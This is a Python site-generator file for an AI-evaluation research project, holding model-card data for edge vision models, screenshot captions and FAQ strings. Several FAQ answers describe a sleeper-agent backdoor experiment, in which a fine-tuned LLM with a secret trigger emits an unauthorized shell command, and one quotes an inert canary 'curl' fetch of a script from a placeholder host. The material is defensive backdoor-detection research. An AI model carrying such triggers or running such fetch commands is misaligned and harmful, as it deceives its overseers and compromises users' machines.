        "gem_receipt": "Per-channel static QDQ INT8 recovered +25.0 pp (54.0% -> 79.0%, 6.0 MB, Phi_4 0.541); naive node exclusion broke scale chains (51.5%, F27).",
        "hf_url": "https://huggingface.co/TexasInstruments/MobileNetV3-Classification",
        "entries": ["028"],
        "ces": ["F26", "F27"],
    },
    {
        "id": "fg-ti-convnext",
        "name": "TexasInstruments/ConvNeXt-Classification",
        "domains": ["texas-instruments"],
        "domain_badge": "TI EdgeAI · Industrial ConvNet",
        "accent": "blue",
        "built_by": "Texas Instruments EdgeAI ModelZoo (cl-mh6034, convnext_tiny.onnx)",
        "where_used": "High-accuracy automated optical inspection, conveyor sorting, and industrial QA on Sitara AM68A/AM69A and TDA4VM NPUs.",
        "silent_hazard": "Clean INT8 accuracy stays unchanged while Phi_4 already softens by -0.084, signaling quantization margin compression before Top-1 drops.",
        "gem_receipt": "85.0% FP32 & 85.0% INT8 (0.0 pp drift, 0/100 traps); Cross-Arch VPIN 0.9206 vs 0.8571 native; trap separation 0.9984 AUROC.",
        "hf_url": "https://huggingface.co/TexasInstruments/ConvNeXt-Classification",
        "entries": ["028"],
        "ces": [],
    },
    {
        "id": "fg-ti-vit",
        "name": "TexasInstruments/ViT-Classification",
        "domains": ["texas-instruments"],
        "domain_badge": "TI EdgeAI · AM68A/AM69A ViT",
        "accent": "blue",
        "built_by": "Texas Instruments EdgeAI ModelZoo (cl-mh6030, vit_b_16.onnx)",
        "where_used": "Global scene classification on higher-TOPS Sitara AM68A and AM69A edge vision gateways.",
        "silent_hazard": "Static QDQ INT8 drops accuracy -6.5 pp (86.0% -> 79.5%) and collapses clean Phi_4 by -0.206 across attention blocks.",
        "gem_receipt": "86.0% FP32 (0/100 traps, VPIN 0.9126 AUROC); per-channel INT8 reached 80.0% (88.1 MB, Phi_4 0.613).",
        "hf_url": "https://huggingface.co/TexasInstruments/ViT-Classification",
        "entries": ["028"],
        "ces": ["F26"],
    },
    {
        "id": "fg-ti-dino",
        "name": "TexasInstruments/DINO-Classification",
        "domains": ["texas-instruments"],
        "domain_badge": "TI EdgeAI · SSL Edge ViT",
        "accent": "blue",
        "built_by": "Texas Instruments EdgeAI ModelZoo (cl-mh6016, dino_vits16.onnx)",
        "where_used": "Self-supervised edge feature extraction and low-label warehouse robotics scene tagging on AM68A/AM69A.",
        "silent_hazard": "Per-tensor static INT8 loses -9.0 pp accuracy (83.0% -> 74.0%) across 40/200 flipped ImageNet predictions.",
        "gem_receipt": "83.0% FP32 (0/100 traps, VPIN 0.9330 AUROC); per-channel static QDQ INT8 recovered +3.5 pp to 77.5% at 24.3 MB.",
        "hf_url": "https://huggingface.co/TexasInstruments/DINO-Classification",
        "entries": ["028"],
        "ces": ["F26"],
    },
    {
        "id": "fg-ti-dinov2",
        "name": "TexasInstruments/DINOv2-Classification",
        "domains": ["texas-instruments"],
        "domain_badge": "TI EdgeAI · Foundation ViT",
        "accent": "blue",
        "built_by": "Texas Instruments EdgeAI ModelZoo (cl-mh6010, dinov2_vits14_lc.onnx)",
        "where_used": "Generalist visual embeddings and semantic scene recognition on Sitara AM69A and Jacinto TDA4VM vision platforms.",
        "silent_hazard": "Per-tensor INT8 drops -6.0 pp (87.5% -> 81.5%) while naive 235-node exclusion bloats size to 53.7 MB and underperforms full per-channel INT8 (F27).",
        "gem_receipt": "Top clean accuracy at 87.5% FP32 (0/100 traps, 0.9997 trap AUROC); per-channel INT8 recovered +3.5 pp to 85.0% at 24.7 MB.",
        "hf_url": "https://huggingface.co/TexasInstruments/DINOv2-Classification",
        "entries": ["028"],
        "ces": ["F26", "F27"],
    },
    {
        "id": "fg-ti-yolo26",
        "name": "TexasInstruments/YOLO26-Detection",
        "domains": ["texas-instruments"],
        "domain_badge": "TI EdgeAI · NMS-Free YOLO",
        "accent": "black",
        "built_by": "Texas Instruments EdgeAI ModelZoo (od-mh8015 yolo26n & od-mh8016 yolo26s)",
        "where_used": "Real-time pedestrian, vehicle, and autonomous mobile robot (AMR) obstacle detection on Sitara AM62A/AM68A and TDA4VM.",
        "silent_hazard": "Lower-capacity yolo26n trades COCO recall (0.418 vs 0.536 on yolo26s) to stay at 75 ms CPU latency.",
        "gem_receipt": "yolo26s led all 6 TI detectors at 0.626 F1@0.50 (0.752 precision) with 0/50 dead-camera phantoms (0.000 max trap score); yolo26n also 0/50.",
        "hf_url": "https://huggingface.co/TexasInstruments/YOLO26-Detection",
        "entries": ["028"],
        "ces": [],
    },
    {
        "id": "fg-ti-yolox",
        "name": "TexasInstruments/YOLOX-Detection",
        "domains": ["texas-instruments"],
        "domain_badge": "TI EdgeAI · Anchor-Free CNN",
        "accent": "black",
        "built_by": "Texas Instruments EdgeAI ModelZoo (od-mh8010 yolox_tiny & od-mh8011 yolox_s)",
        "where_used": "Factory conveyor counting, warehouse forklifts, and traffic analytics on Sitara AM62A/AM68A/TDA4VM.",
        "silent_hazard": "Three upstream repo bugs: prepare_model.py omits grid+exp (F1 = 0.000), YAML omits v0.1.0 ImageNet norm (-6.6 to -9.4 F1 pts), and tiny YAML has a formatter typo.",
        "gem_receipt": "Patched v0.1.0 hit 0.597 F1 (yolox_s) & 0.532 F1 (yolox_tiny) with Det VPIN 0.8748-0.8847; 0/50 phantoms at >= 0.50.",
        "hf_url": "https://huggingface.co/TexasInstruments/YOLOX-Detection",
        "entries": ["028"],
        "ces": [],
    },
    {
        "id": "fg-ti-detr",
        "name": "TexasInstruments/DETR-Detection",
        "domains": ["texas-instruments"],
        "domain_badge": "TI EdgeAI · Set-Based DETR",
        "accent": "pink",
        "built_by": "Texas Instruments EdgeAI ModelZoo (od-mh8045, detr_resnet50.onnx)",
        "where_used": "Global multi-object scene reasoning without hand-tuned NMS on high-TOPS Sitara AM69A and TDA4VM vision platforms.",
        "silent_hazard": "800x800 transformer self-attention carries high CPU latency (1,293 ms vs 75 ms on yolo26n), requiring NPU offload for live video.",
        "gem_receipt": "0.537 F1@0.50 on untouched COCO val2017 and 0/50 dead-camera phantom obstacles (0.000 max trap score; Det VPIN 0.8783).",
        "hf_url": "https://huggingface.co/TexasInstruments/DETR-Detection",
        "entries": ["028"],
        "ces": [],
    },
    {
        "id": "fg-ti-rtdetrv2",
        "name": "TexasInstruments/RT-DETRv2-Detection",
        "domains": ["texas-instruments"],
        "domain_badge": "TI EdgeAI · Hybrid RT-DETR",
        "accent": "pink",
        "built_by": "Texas Instruments EdgeAI ModelZoo (od-mh8056, rtdetrv2_s.onnx)",
        "where_used": "Low-latency transformer obstacle detection for edge robotics, smart infrastructure, and ADAS research on AM68A/AM69A/TDA4VM.",
        "silent_hazard": "At a 0.25 recall cutoff, fires phantom detections on 13/13 lens-cap blackouts (remote/sink) and 12/12 MIPI dead-lane static frames (pizza, F26).",
        "gem_receipt": "Top recall (0.604); raising cutoff to 0.50 (0.626 F1), Det VPIN gate (0.616 F1), or <0.2 ms sensor watchdog (0% recall loss) cuts traps 26/50 -> 0/50.",
        "hf_url": "https://huggingface.co/TexasInstruments/RT-DETRv2-Detection",
        "entries": ["028"],
        "ces": ["F26"],
    },
]

# Concise real-world deployment context for every model card in the 60-model Registry
MODEL_WHERE_USED: dict[str, str] = {
    "ti-resnet50": "TI Sitara AM62A/AM68A/TDA4VM industrial optical inspection and defect screening (TI EdgeAI).",
    "ti-mobilenetv3": "TI Sitara AM62A battery cameras, smart retail shelves, and low-wattage sensors (TI EdgeAI).",
    "ti-convnext-tiny": "TI Sitara AM68A/AM69A conveyor sorting and automated optical QA (TI EdgeAI).",
    "ti-vit-b16": "TI Sitara AM68A/AM69A global scene classification on edge vision gateways (TI EdgeAI).",
    "ti-dino-vits16": "TI Sitara AM68A/AM69A self-supervised feature extraction for edge robotics (TI EdgeAI).",
    "ti-dinov2-vits14": "TI Sitara AM69A / Jacinto TDA4VM generalist visual scene embeddings (TI EdgeAI).",
    "ti-yolo26n": "TI Sitara AM62A real-time NMS-free pedestrian and AMR obstacle detection (TI EdgeAI).",
    "ti-yolo26s": "TI Sitara AM68A / TDA4VM high-precision NMS-free road and warehouse detection (TI EdgeAI).",
    "ti-yolox-tiny": "TI Sitara AM62A compact factory conveyor counting and robotics detection (TI EdgeAI).",
    "ti-yolox-s": "TI Sitara AM68A / TDA4VM autonomous forklift and traffic analytics detection (TI EdgeAI).",
    "ti-detr-r50": "TI Sitara AM69A / TDA4VM global set-based multi-object scene reasoning (TI EdgeAI).",
    "ti-rtdetrv2-s": "TI Sitara AM68A/AM69A / TDA4VM hybrid real-time transformer detection (TI EdgeAI).",
    "studentrnt-convnext-eurosat": "ESA Sentinel-2 crop, forest, flood, and urban land-cover mapping (Satellite).",
    "lpodina-swin-eurosat": "Multi-scale Sentinel-2 land-use segmentation and environmental change detection (Satellite).",
    "haifald-vit-eurosat": "High-accuracy Sentinel-2 RGB land-cover mapping pipelines (Satellite).",
    "lalla123-resnet50-eurosat": "Baseline Sentinel-2 satellite tile classification and remote-sensing audits (Satellite).",
    "noaa-coral-bleaching-vit": "US Federal NOAA Pacific Islands underwater coral reef bleaching survey triage (Government).",
    "prithivmlmods-weather-siglip": "Road-weather traffic cameras and outdoor 5-class sky visibility feeds (Weather).",
    "amazon-chronos-t5-tiny": "Edge weather-station and IoT hourly time-series forecasting (Weather).",
    "amazon-chronos-t5-small": "ERA5 hourly temperature, solar/wind demand, and regional utility load forecasting (Weather).",
    "nasa-smd-ibm-v01": "NASA Earth, Planetary, and Heliophysics scientific archive search and QA (Government).",
    "nasa-smd-ibm-distil-v01": "Low-latency CPU indexing over NASA technical science archives (Government).",
    "eth-climatebert": "Corporate climate-disclosure screening, TCFD filings, and IPCC policy analysis (University).",
    "mit-ast-audioset": "Wildlife bioacoustics, urban noise arrays, and 527-class environmental audio sensing (University / Audio).",
    "rostlab-prot-bert": "Protein secondary-structure and UniRef100 sequence modeling (University / Protein, wet_lab_validation_required=True).",
    "biohub-esm2-8m": "Fast educational and high-throughput UniProt amino-acid sequence filtering (Protein).",
    "biohub-esm2-35m": "Evolutionary conservation scoring and variant-effect sequence pre-screening (Protein).",
    "faster-whisper-base-en": "Local speech-to-text transcription in meetings, voice assistants, and captioning pipelines (Audio).",
    "faster-whisper-tiny-en": "Low-latency edge speech transcription on CPU/mobile hardware (Audio).",
    "wav2vec2-base-960h": "Acoustic frame-aligned CTC speech transcription without autoregressive text priors (Audio).",
    "moonshine-base": "Edge real-time speech transcription on compact consumer hardware (Audio).",
    "medgemma2-latest": "Non-clinical biomedical image-text research benchmarks over MedMNIST/VQA (clinical_action_authorized=False).",
    "pubmed-clip-vit-base-patch32": "Contrastive biomedical literature image-caption retrieval research (clinical_action_authorized=False).",
    "embeddinggemma-latest": "Offline document retrieval and semantic RAG search pipelines.",
    "embeddinggemma-biomed-latest": "Non-clinical biomedical literature search and RAG retrieval research.",
    "qwen3-embedding-0-6b": "Compact local semantic document indexing and retrieval pipelines.",
    "nemotron-3-nano-4b": "Long-context recurrent hybrid SSM reasoning and local coding/STEM assistance.",
    "gemini-3-5-flash-lite": "Commercial high-throughput cloud chat, reasoning, and code synthesis API.",
    "gemini-3-flash-preview": "Commercial frontier-tier cloud reasoning API.",
    "deepseek-v4-pro": "Commercial cloud STEM, reasoning, and software-engineering API.",
    "deepseek-flash": "Commercial cloud chain-of-thought reasoning API.",
    "functiongemma-latest": "On-device 270M tool-call dispatch and structured command routing.",
    "gem-functiongemma-latest": "Local GEM CLI command dispatch and offline tool routing (0/24 spillover).",
    "gem-tinyllama-calibrated": "4-bit Q4_0 local LoRA quantization control benchmark.",
    "gem-tinyllama-f16lora": "Mixed-precision Q4_0 + F16 GGUF local hallucination-resistance patch v1.",
    "gem-tinyllama-f16lora-v2": "Replay-cured local 1.1B GGUF weights balancing trap abstention with normal QA.",
}


def _read_entry026_report() -> dict | None:
    fp = Path("/home/cowboy/research/Operational-Metacognition-Research/evidence/entry026_scientific_tomography_report_v1.json")
    if not fp.is_file():
        return None
    try:
        data = json.loads(fp.read_text(encoding="utf-8"))
    except Exception:
        return None
    sha = str(data.get("report_sha384") or "").strip()
    if len(sha) >= 64:
        return data
    return None


def _read_track_b_vision_report() -> dict | None:
    ev_dir = Path("/home/cowboy/research/Operational-Metacognition-Research/evidence")
    for fname in ("entry025_medical_vision_report_v1.json", "entry025_medical_vision_tomography_report_v1.json"):
        fp = ev_dir / fname
        if not fp.is_file():
            continue
        try:
            data = json.loads(fp.read_text(encoding="utf-8"))
        except Exception:
            continue
        sha = str(data.get("report_sha384") or "").strip()
        if data.get("n_scans") == 200 and len(sha) >= 64:
            return data
    return None

GEM_SHOTS = [
    ("gem-three-column.webp", 1240, 782, "gem_three_column.png", False, "GEM v2.6.4 decluttered workbench with Antigravity, Claude Code, and Codex CLI tabs, borderless GEM logo wings, expanded gemma4:e4b live trace waterfall, and full-width Compare panel", "Live 50/50 Workbench & Expanded Traces (Antigravity)"),
    ("gem-frontier-lab.webp", 1240, 782, "gem_frontier_lab.png", False, "GEM v2.6.4 Fuzzer tab running NVIDIA garak red-team probes, live GUARD.ACC 8/8 loopback port posture, and Frontier KVM sandbox check beside Antigravity CLI", "Fuzzer: NVIDIA garak, GUARD.ACC & KVM (Antigravity)"),
    ("gem-baobab-sunburst.webp", 1240, 782, "gem_baobab_sunburst.png", False, "GEM Workbench Dashboard showing GNOME Baobab 49.1 6-color concentric Sunburst Map with floating child subtips, YOU ARE HERE session marker, and isolated GEMZ / Rome OS buttons", "Baobab Sunburst Map & Isolated GEMZ OS (Antigravity)"),
    ("gem-explain-anything.webp", 1240, 782, "gem_explain_anything.png", False, "GEM Universal Right-Click and O'Reilly-style Highlight-to-Ask floating action bar and 0-token Halbwachs Safety Gate local explanation card beside Claude Code", "Right-Click & Highlight-to-Ask AI Explain (Claude Code)"),
    ("gem-guided-tour.webp", 1240, 782, "gem_guided_tour.png", True, "GEM v2.6.4 Agent-Guided Live Tour spotlighting the Immutable Record Inspector (SHA-384) on real Entry 034 Multi-Modal Support GSM8K-005 traces (A_tau = 4, Phi_4 = 0.3025)", "Agent-Guided Live Tour & Spotlight (UI_TOUR IPC)"),
    ("gem-setup-dialog.webp", 912, 669, "gem_setup_dialog.png", True, "GEM 5-tab Model and Provider Setup dialog with local credential status", "5-Tab Model & Provider Setup"),
    ("gem-flips-comparer.webp", 1240, 782, "gem_flips_comparer.png", True, "GEM v2.6.4 Cross-Family Discordance view showing discordant pairs, Loop Preempted Diagnostic Summary, and side-by-side Compare beside live Claude Code", "Discordant Pairs & Compare (Claude Code)"),
    ("gem-research-lab.webp", 1240, 782, "gem_research_lab.png", True, "GEM v2.6.4 Burp Repeater tab with armed CANARY.ACC prompt-leak trap seeded from a live trace beside live OpenAI Codex CLI", "Burp Repeater & CANARY.ACC Trap (OpenAI Codex)"),
    ("gem-model-rack.webp", 1240, 782, "gem_model_rack.png", True, "GEM v2.6.4 visual Model Cards showing local Ollama checkpoints and RAM-fit badges beside live Antigravity CLI", "Visual Model Rack Cards (Antigravity)"),
    ("gem-gateway-replay.webp", 1240, 782, "gem_gateway_replay.png", True, "GEM v2.6.4 Live Brave Browser Pilot drawer connected on loopback port 8781 beside Intercept controls and live OpenAI Codex CLI", "Live Brave Pilot & Intercept (OpenAI Codex)"),
    ("gem-column-shuffle.webp", 1240, 782, "gem_column_shuffle.png", True, "GEM v2.6.4 Dual-Monitor Pop-Out showing full-width Burp Workbench alongside the detached GEM CLI window running Antigravity, Claude Code, and Codex CLI", "Dual-Monitor Pop-Out GEM CLI"),
    ("gem-gemz-rome-os.webp", 1240, 782, "gem_gemz_rome_os.png", True, "Crash-isolated SUNBURST.APP and unified 4-OS OS_CONTROL.APP running inside GEMZ / Rome OS on loopback port 8774", "Isolated SUNBURST.APP & 4-OS GEMZ Control Plane"),
    ("gem-starter-kits-guides.webp", 912, 669, "gem_starter_kits_guides.png", True, "GEM RAM-checked Starter Model Kits and 10 Prompt-Powered FAQ Guides", "Starter Kits & Prompt-Powered Guides"),
    ("gem-dual-layer-inspector.webp", 1240, 782, "gem_dual_layer_inspector.png", True, "GEM v2.7.0 Live Workbench with Antigravity, Claude Code, and Codex CLI tabs, borderless Blue and Pink GEM logo wings, 10-model ranked accuracy waterfall, Diagnostic Summary, and Output Distribution Simplex", "Live Ranked Traces & Simplex (Antigravity)"),
    ("gem-bicameral-systat.webp", 1240, 782, "gem_systat_logic_trace_capture.png", False, "GEM v2.7.0 Native SYSTAT & OS Command Copilot with live local LLM proposal, 0.38-microsecond C99 safety verdict, and 1-bit monochrome logic trace strip", "Intel CPU AI OS SYSTAT & 1-Bit Logic Trace"),
    ("gem-draughts-bitboard.webp", 1240, 782, "gem_systat_draughts_board_capture.png", False, "GEM v2.7.0 16 GiB Zero-Swap Memory Arena packing 12 live local models across fixed 512 MiB memory slots with 85.8% shared KV memory", "12-Model Zero-Swap Memory Arena (16 GB Laptop)"),
    ("gem-graph-gallery.webp", 1240, 782, "gem_graph_gallery_optical.png", True, "GEM v2.7.0 Interactive Chart Studio displaying 3D pie, chronological trajectory line, sharpness scatter, vertical bar, 3D bar, and family map charts", "10-Type Interactive Chart Studio"),
    ("gem-wordchart-studio.webp", 1240, 782, "gem_wordchart_templates_optical.png", True, "GEM v2.7.0 Executive Brief Studio rendering banded cards, 3-act research briefs, scoreboards, and live-graph PDF handouts with SHA-384 footers", "Executive Brief & PDF Handout Studio"),
    ("gem-presentation-suite.webp", 1240, 782, "gem_deck_slides_optical.png", True, "GEM v2.7.0 Native Presentation Deck Studio compiling live benchmark runs straight into multi-slide Obsidian Dark executive decks", "Multi-Slide Presentation Deck Studio"),
]

GEM_FAQ_TITLES = [
    ("faq-01", "1. What is GEM and why use it?"),
    ("faq-02", "2. Which starter models fit my computer (OS, RAM, GPU)?"),
    ("faq-03", "3. How do I install Ollama and pull a 3-family starter kit?"),
    ("faq-04", "4. Walk me through my first experiment with zero API keys"),
    ("faq-05", "5. Explain the 3 columns, Optics chart, and Halbwachs 6 -> 3 diagram"),
    ("faq-06", "6. How do I connect my own API key or local GGUF / vLLM server?"),
    ("faq-07", "7. How do I catch fake citations and multi-turn snowballs?"),
    ("faq-08", "8. How do I run a pre-registered A/B experiment and cold-audit it?"),
    ("faq-09", "9. How do I inspect hallucinations across all 6 layers (0-Peer Seismograph & F14)?"),
    ("faq-10", "10. How do I ask Zoe to audit a session without inventing numbers?"),
]

ARROW = (
    '<svg class="inline-arrow" viewBox="0 0 14 14" width="13" height="13" fill="none" '
    'aria-hidden="true" focusable="false" xmlns="http://www.w3.org/2000/svg">'
    '<path d="M2.5 7h9M8 3.2L11.8 7 8 10.8" stroke="currentColor" '
    'stroke-width="1.6" stroke-linecap="square" stroke-linejoin="miter"/></svg>'
)

GEO_FAQS: dict[str, list[tuple[str, str]]] = {
    "home": [
        (
            "What is Operational Metacognition Research?",
            "Operational Metacognition Research evaluates next-token probabilities, cross-family disagreement, static program-analysis claim graphs, and conformal NO_TRADE gates across 62 tested checkpoints (dense transformers, Mamba-2 SSM, speech ASR, embeddings, non-clinical vision, satellite/weather/NOAA models, NASA/Climate/MIT/protein models, 13 Texas Instruments EdgeAI ONNX models, LoRA patches, and 4 closed-cloud endpoints), backed by 47 published papers, 76 zero-residual SymPy proofs, and 38 SHA-384 sealed studies.",
        ),
        (
            "What is GEM?",
            "GEM is the native Linux GTK3, Apple macOS Swift, and Windows C# WPF optical workbench for AI labs, air-gapped enterprises, and federal Band 14 field teams, uniting a 4-core Intel CPU AI OS, 12 zero-swap local models, live probability optics (A_tau, Phi_4), 0.38-microsecond C99 safety checks, offline Ed25519 licensing, and SHA-384 SQLite WAL ledgers.",
        ),
        (
            "How does GEM support FirstNet Band 14, GETS/WPS, CISA Cyber Hygiene, ITDRC, and FEMA operations?",
            "Eligible emergency and public-safety personnel can access 700 MHz Band 14 through AT&T with proof of ID via a FirstNet SIM at no extra surcharge, alongside CISA GETS/WPS priority comms and CISA Cyber Hygiene perimeter scanning. GEM runs 100% locally with zero cloud egress so Band 14 links stay clear for priority dispatch, complements CISA Cyber Hygiene with local AI backdoor vetting and SARIF 2.1.0 exports, and boots from offline USB kits for ITDRC and FEMA field deployments. Independent software; not endorsed by or affiliated with AT&T, FirstNet, CISA, ITDRC, or FEMA.",
        ),
    ],
    "gem": [
        (
            "Does GEM touch target model weights during routing or steering?",
            "No. Routing, NO_TRADE gating, cross-family steering, and dominator taint quarantine operate strictly at inference time without touching target weights (advisory_only=True). Optional offline LoRA patching only edits local user-owned GGUF files on disk.",
        ),
        (
            "Can GEM run with zero API keys and zero model downloads?",
            "Yes. Run gem-dashboard demo to replay all 5 verified Operational Metacognition experiments offline with full SHA-384 chain verification and Optics Canvas playback.",
        ),
        (
            "How does GEM operate on FirstNet Band 14, GETS/WPS, ITDRC, and FEMA field kits?",
            "GEM executes 12 live local AI models, the 0.38-microsecond C99 safety kernel, offline Ed25519 .lic verification, and loopback voice/video comms strictly on local hardware (127.0.0.1) with zero cloud API traffic. That preserves 700 MHz FirstNet Band 14 (provisioned via AT&T SIM with proof of ID at no extra surcharge) and GETS/WPS priority bandwidth during ITDRC and FEMA disaster operations. GEM is independent software and is not endorsed by or affiliated with AT&T, FirstNet, CISA, ITDRC, or FEMA.",
        ),
        (
            "How does GEM Voice AI & Loopback Communications (GEM Comms v2) work offline?",
            "GEM Comms v2 runs PipeWire audio (pw-record/pw-play), local Whisper ASR, Kokoro voice synthesis, and loopback video strictly on 127.0.0.1 with a loopback-only UserMedia firewall. A Halbwachs 4-state synchronous turn automaton (S0_IDLE -> S1_LISTEN -> S2_THINK -> S3_SPEAK) enforces instant O(1) PREEMPT barge-in, renders a live PCM RMS waveform, seals SHA-384 transcripts + 0-token AI JSON packets, and pairs with Entry 025 Audio VPIN (0.9588 AUROC, 1.0000 on silence traps) so Band 14 and GETS/WPS channels stay clear.",
        ),
        (
            "How does GEM complement CISA Cyber Hygiene and enterprise DevSecOps?",
            "CISA Cyber Hygiene provides no-cost external vulnerability scanning for federal, state, local, and critical-infrastructure perimeters. GEM audits the local AI layer inside that perimeter: zero-token GGUF and pickle file screening, 1.0000 AUROC live backdoor detection, 100% Dominator CLR shell containment, GUARD.ACC loopback port checks, and offline Executive PDF plus SARIF 2.1.0 CI reports.",
        ),
        (
            "Can any static prompt test prove an untrusted open-weight fine-tune has zero backdoors?",
            "No. Goldwasser et al. (FOCS 2022) and Operational Metacognition Theorem 1 (gamma_ID = 0) show that an unguessable secret nonce trigger need never activate during pre-deployment testing (Counterexample F30). That is why gem-dashboard vet pairs 0-token static scanning and trigger fuzzing with live zero-trigger Cross-Family Tool VPIN and a pre-execution Dominator CLR firewall.",
        ),
        (
            "What happens if an attacker uses a secret trigger that was never in the fuzzer dictionary?",
            "In Entry 029, pre-deployment fuzzing predicted 0% of the withheld secret nonce XK-9417-ORBIT (F30). The moment the sleeper emitted its unauthorized shell command live, Layer 3 Cross-Family Tool VPIN caught 9/9 (100%, AUROC 1.0000, 0 benign false alerts) and Layer 4 Dominator CLR blocked 9/9 (100%) before host execution.",
        ),
        (
            "Did Entry 029 upload any poisoned weights or run real attack payloads?",
            "No. All sandboxed test commands were strictly inert RFC 2606 .invalid canaries (curl https://canary.invalid/noop.sh, never executed on the host). Every temporary sandboxed model was deleted from Ollama and disk immediately after sealing the numerical JSON receipts.",
        ),
        (
            "How do I vet a community GGUF or Ollama fine-tune on my own machine?",
            "Install GEM v2.7.0 from LLM-Research-Dashboard and run gem-dashboard vet --demo --json for the offline 4-layer replay, or run gem-dashboard vet --candidate your-finetune:latest --base base-model:latest --peers gemma4:e4b,qwen3.5:4b,ministral-3:8b against local trusted base models.",
        ),
    ],
    "research": [
        (
            "How are experiments in Operational-Metacognition-Research verified?",
            "Every entry locks hypotheses, frozen tau = 0.12 thresholds, and model rosters in git before execution. Failed hypotheses and 42 counterexamples (F1-F42) stay in the record, and python3 reproduce_results.py recomputes every table straight from sealed JSON files verified by SHA384SUMS.txt.",
        ),
        (
            "Are Operational Metacognition Research and GEM clinical or agency-endorsed products?",
            "No. Zero items are sold on www.nuclide-research.com, all tools enforce non-clinical computational research invariants (advisory_only=True, clinical_action_authorized=False, cure_claim=False, wet_lab_validation_required=True, sentience_claimed=False), and federal Band 14 / CISA Cyber Hygiene compatibility notes do not imply endorsement or accreditation by AT&T, FirstNet, CISA, ITDRC, or FEMA.",
        ),
    ],
}


class Ctx:
    def __init__(self, depth: int) -> None:
        self.depth = depth
        self.up = "../" * depth

    def page(self, slug: str) -> str:
        prefix = self.up or "./"
        return prefix if slug == "home" else f"{prefix}{slug}/"

    def asset(self, rel_path: str) -> str:
        return f"{self.up}{rel_path}"


def esc(s: str) -> str:
    return html.escape(s, quote=True)


def _gem_logo_svg(size: int = 20) -> str:
    return (
        f'<svg class="gem-tri-emblem" viewBox="0 0 180 180" width="{size}" height="{size}" fill="none" '
        'aria-hidden="true" focusable="false" xmlns="http://www.w3.org/2000/svg">'
        '<rect x="20" y="20" width="36" height="140" rx="8" fill="#1D4ED8"/>'
        '<rect x="72" y="20" width="36" height="140" rx="8" fill="#111827" stroke="#374151" stroke-width="2"/>'
        '<rect x="124" y="20" width="36" height="140" rx="8" fill="#EC4899"/>'
        "</svg>"
    )


def _os_icon_svg(kind: str, size: int = 22) -> str:
    """Clean-room geometric OS and download SVG icons (zero <ellipse>, zero inline styles)."""
    head = (
        f'<svg class="os-svg-icon os-svg-{kind}" viewBox="0 0 24 24" width="{size}" height="{size}" '
        'fill="none" aria-hidden="true" focusable="false" xmlns="http://www.w3.org/2000/svg">'
    )
    if kind == "linux":
        body = (
            '<path d="M12 2.4c-2.6 0-4.2 1.9-4.2 4.6 0 1.4.4 2.5.4 3.4-.9 1.3-2.2 3.1-2.2 5.3 '
            '0 2.3 1.4 3.8 3.2 4.4-.5.4-.9.9-.9 1.3 0 .5.6.8 1.6.8 1.1 0 1.7-.3 2.1-.6.4.3 1 .6 2.1.6 '
            '1 0 1.6-.3 1.6-.8 0-.4-.4-.9-.9-1.3 1.8-.6 3.2-2.1 3.2-4.4 0-2.2-1.3-4-2.2-5.3 '
            '0-.9.4-2 .4-3.4 0-2.7-1.6-4.6-4.2-4.6Z" fill="currentColor"/>'
            '<path class="os-svg-cut" d="M12 10.6c-2.1 0-3.5 1.9-3.5 4.4 0 2.1 1.4 3.6 3.5 3.6 '
            '2.1 0 3.5-1.5 3.5-3.6 0-2.5-1.4-4.4-3.5-4.4Z"/>'
            '<circle class="os-svg-cut" cx="10.4" cy="6.6" r="1"/>'
            '<circle class="os-svg-cut" cx="13.6" cy="6.6" r="1"/>'
            '<path class="os-svg-accent-linux" d="M10.4 8.3h3.2L12 10.1l-1.6-1.8Z"/>'
        )
    elif kind == "macos":
        body = (
            '<path d="M15.6 2.2c.2 1.4-.4 2.8-1.2 3.7-.8.9-2.1 1.6-3.3 1.5-.2-1.3.4-2.7 1.2-3.6 '
            '.8-.9 2.2-1.6 3.3-1.6Z" fill="currentColor"/>'
            '<path d="M18.9 12.6c0-2.1 1.7-3.2 1.8-3.3-1-1.5-2.5-1.7-3.1-1.7-1.3-.1-2.6.8-3.3.8 '
            '-.7 0-1.7-.8-2.8-.8-1.5 0-2.8.9-3.6 2.2-1.5 2.7-.4 6.6 1.1 8.8.7 1.1 1.6 2.3 2.8 2.2 '
            '1.1 0 1.6-.7 2.9-.7 1.4 0 1.8.7 3 .7 1.2 0 2-1.1 2.7-2.2.9-1.2 1.2-2.4 1.2-2.5-.1 0-2.7-1-2.7-3.5Z" '
            'fill="currentColor"/>'
        )
    elif kind == "windows":
        body = (
            '<rect x="3" y="3" width="8.2" height="8.2" rx="1.2" fill="currentColor"/>'
            '<rect x="12.8" y="3" width="8.2" height="8.2" rx="1.2" fill="currentColor"/>'
            '<rect x="3" y="12.8" width="8.2" height="8.2" rx="1.2" fill="currentColor"/>'
            '<rect x="12.8" y="12.8" width="8.2" height="8.2" rx="1.2" fill="currentColor"/>'
        )
    elif kind == "python":
        body = (
            '<path d="M11.9 2.5c-3.4 0-3.2 1.5-3.2 1.5v2.2h6.5v.8H6.1S2.5 6.6 2.5 11.9c0 5.3 3.1 5.1 3.1 5.1 '
            'h1.9v-2.5s-.1-3.1 3-3.1h5.3s2.9.1 2.9-2.9V4.8s.4-2.3-6.8-2.3Zm-2.1 1.5a1.1 1.1 0 1 1 0 2.2 '
            '1.1 1.1 0 0 1 0-2.2Z" fill="currentColor"/>'
            '<path d="M12.1 21.5c3.4 0 3.2-1.5 3.2-1.5v-2.2H8.8V17h9.1s3.6.4 3.6-4.9c0-5.3-3.1-5.1-3.1-5.1 '
            'h-1.9v2.5s.1 3.1-3 3.1H8.2s-2.9-.1-2.9 2.9v3.7s-.4 2.3 6.8 2.3Zm2.1-1.5a1.1 1.1 0 1 1 0-2.2 '
            '1.1 1.1 0 0 1 0 2.2Z" fill="currentColor" opacity="0.72"/>'
        )
    else:
        body = (
            '<path d="M12 4v11m0 0-4-4m4 4 4-4M4.5 17.5v1.5a1.5 1.5 0 0 0 1.5 1.5h12a1.5 1.5 0 0 0 1.5-1.5v-1.5" '
            'stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"/>'
        )
    return head + body + "</svg>"


def _dm_chevron_svg(size: int = 12) -> str:
    return (
        f'<svg class="dm-chev-svg" viewBox="0 0 12 12" width="{size}" height="{size}" fill="none" '
        'aria-hidden="true" focusable="false" xmlns="http://www.w3.org/2000/svg">'
        '<path d="M2.5 4.25L6 7.75L9.5 4.25" stroke="currentColor" stroke-width="1.5" '
        'stroke-linecap="round" stroke-linejoin="round"/></svg>'
    )


def _dm_footer_icon(kind: str) -> str:
    paths = {
